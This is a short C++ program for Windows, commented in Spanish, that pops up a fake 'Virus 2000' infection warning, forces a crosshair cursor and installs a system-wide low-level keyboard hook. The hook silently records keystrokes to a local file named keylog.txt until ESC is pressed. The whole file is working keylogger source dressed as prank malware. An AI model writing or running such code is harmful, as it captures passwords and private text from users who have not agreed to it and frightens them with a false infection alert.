#include <windows.h>
#include <fstream>

HHOOK hHook;
std::ofstream logFile("keylog.txt");
HCURSOR originalCursor;
HCURSOR crossCursor;

void cambiarCursor()
{
    // Guardar el cursor original
    originalCursor = GetCursor();
    crossCursor = LoadCursor(NULL, IDC_CROSS);
    SetCursor(crossCursor);
}

void restaurarCursor()
{
    // Restaurar el cursor por defecto del sistema de forma permanente
    HCURSOR defaultCursor = LoadCursor(NULL, IDC_ARROW);
    SetCursor(defaultCursor);

    // Forzar la restauración del cursor del sistema
    SystemParametersInfo(SPI_SETCURSORS, 0, NULL, SPIF_UPDATEINIFILE | SPIF_SENDCHANGE);
}

LRESULT CALLBACK HookCallback(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode >= 0 && wParam == WM_KEYDOWN)
    {
        KBDLLHOOKSTRUCT *kbd = (KBDLLHOOKSTRUCT *)lParam;

        // Si presionan ESC, terminar el programa
        if (kbd->vkCode == VK_ESCAPE)
        {
            PostQuitMessage(0);
            return CallNextHookEx(hHook, nCode, wParam, lParam);
        }

        char key = MapVirtualKeyA(kbd->vkCode, MAPVK_VK_TO_CHAR);

        // Escribir teclas especiales de forma legible
        if (kbd->vkCode == VK_SPACE)
        {
            logFile << " ";
        }
        else if (kbd->vkCode == VK_RETURN)
        {
            logFile << "[ENTER]";
        }
        else if (kbd->vkCode == VK_BACK)
        {
            // Ignorar backspaces para un log más limpio
            // logFile << "[BACKSPACE]";
        }
        else if (key >= 32 && key <= 126)
        {
            logFile << key;
        }
        else
        {
            // Ignorar teclas especiales para un log más limpio
            // logFile << "[" << kbd->vkCode << "]";
        }
        logFile.flush(); // Asegurar que se escriba inmediatamente
    }
    return CallNextHookEx(hHook, nCode, wParam, lParam);
}

// Callback para el timer que mantiene el cursor cambiado
VOID CALLBACK TimerCallback(HWND hwnd, UINT uMsg, UINT_PTR idEvent, DWORD dwTime)
{
    SetCursor(crossCursor);
}

int main()
{
    MessageBoxA(NULL, "¡Tu PC ha sido infectada!", "Virus 2000", MB_ICONERROR | MB_OK);
    cambiarCursor();

    HINSTANCE hInstance = GetModuleHandle(NULL);
    hHook = SetWindowsHookEx(WH_KEYBOARD_LL, HookCallback, hInstance, 0);

    // Crear un timer para mantener el cursor cambiado
    UINT_PTR timerId = SetTimer(NULL, 0, 100, TimerCallback); // Cada 100ms

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0))
    {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    // Limpiar recursos
    KillTimer(NULL, timerId);
    UnhookWindowsHookEx(hHook);
    restaurarCursor();
    logFile.close();

    return 0;
}